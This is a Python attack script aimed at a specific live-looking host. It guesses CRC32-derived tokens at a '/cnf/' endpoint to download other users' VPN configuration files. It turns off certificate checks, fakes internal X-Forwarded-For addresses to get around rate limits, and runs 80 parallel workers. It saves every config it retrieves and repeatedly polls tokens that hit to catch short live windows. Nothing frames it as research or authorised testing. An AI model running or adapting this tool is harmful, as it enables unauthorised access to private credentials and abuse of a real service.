import os, sys, zlib, time, urllib.request, ssl, collections, subprocess
from concurrent.futures import ThreadPoolExecutor

START = int(os.environ.get('START','1'))
COUNT = int(os.environ.get('COUNT','30'))
DUR   = int(os.environ.get('DUR','900'))
SHARD = int(os.environ.get('SHARD','0'))
MODE  = os.environ.get('MODE','hunt')       # hunt = continuous passes ; sweep = one pass then poll hits
WORKERS = int(os.environ.get('WORKERS','80'))
URL = "https://vpnzy.cardtonic.com/cnf/"

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def tok(cid, off):
    u = zlib.crc32(f"{cid}-{off}".encode()) & 0xffffffff
    s = u - 0x100000000 if u >= 0x80000000 else u
    return format(abs(s), 'x')

cands = [(cid, off, tok(cid, off)) for cid in range(START, START+COUNT) for off in range(1000)]

try:
    eip = subprocess.run(["curl","-s","--max-time","10","https://api.ipify.org"],capture_output=True,text=True,timeout=15).stdout.strip()
except Exception:
    eip = "?"
print(f"[shard {SHARD}] egress={eip} mode={MODE} cids={START}..{START+COUNT-1} cands={len(cands)} workers={WORKERS} dur={DUR}", flush=True)

cnt = collections.Counter(); hits = []
start = time.time()

def fetch(item):
    cid, off, token = item
    req = urllib.request.Request(URL + token, headers={
        "Accept": "application/json", "User-Agent": "curl/8.0",
        "X-Forwarded-For": f"10.8.0.{1 + ((cid + off) % 254)}"})
    try:
        with urllib.request.urlopen(req, timeout=20, context=ctx) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, b""
    except Exception:
        return -1, b""

def log_hit(st, cid, off, token, body):
    print(f"HIT status={st} cid={cid} off={off} tok={token}", flush=True)
    hits.append((st, cid, off, token))
    if st == 200:
        fn = f"config_cid{cid}_{token}.conf"
        open(fn,'wb').write(body)
        print(f"CONFIG_SAVED {fn} bytes={len(body)}", flush=True)
        print("CONFIG_HEAD:"+body[:500].decode('utf-8','replace'), flush=True)

def pass_once():
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futs = [ex.submit(fetch, it) for it in cands]
        for it, f in zip(cands, futs):
            st, body = f.result()
            cnt[st] += 1
            if st not in (404, -1, 403, 429):
                log_hit(st, it[0], it[1], it[2], body)

passes = 0
while True:
    pass_once()
    passes += 1
    el = time.time() - start
    print(f"[shard {SHARD}] pass {passes} t={el:.0f}s statuses={dict(cnt)}", flush=True)
    if hits:
        # tight-poll the known tokens to catch the 5-min live window
        while time.time() - start < DUR:
            for (s, cid, off, token) in list(hits):
                st, body = fetch((cid, off, token))
                cnt[st] += 1
                if st == 200:
                    log_hit(st, cid, off, token, body)
            time.sleep(0.2)
        break
    if MODE != 'hunt' or el > DUR:
        break

print(f"[shard {SHARD}] FINAL egress={eip} passes={passes} elapsed={time.time()-start:.0f}s statuses={dict(cnt)} hits={len(hits)}", flush=True)
with open(f"result_shard{SHARD}.txt","w") as f:
    f.write(f"shard={SHARD} egress={eip} mode={MODE} cids={START}..{START+COUNT-1} statuses={dict(cnt)}\n")
    for st,cid,off,token in hits:
        f.write(f"HIT status={st} cid={cid} off={off} tok={token}\n")
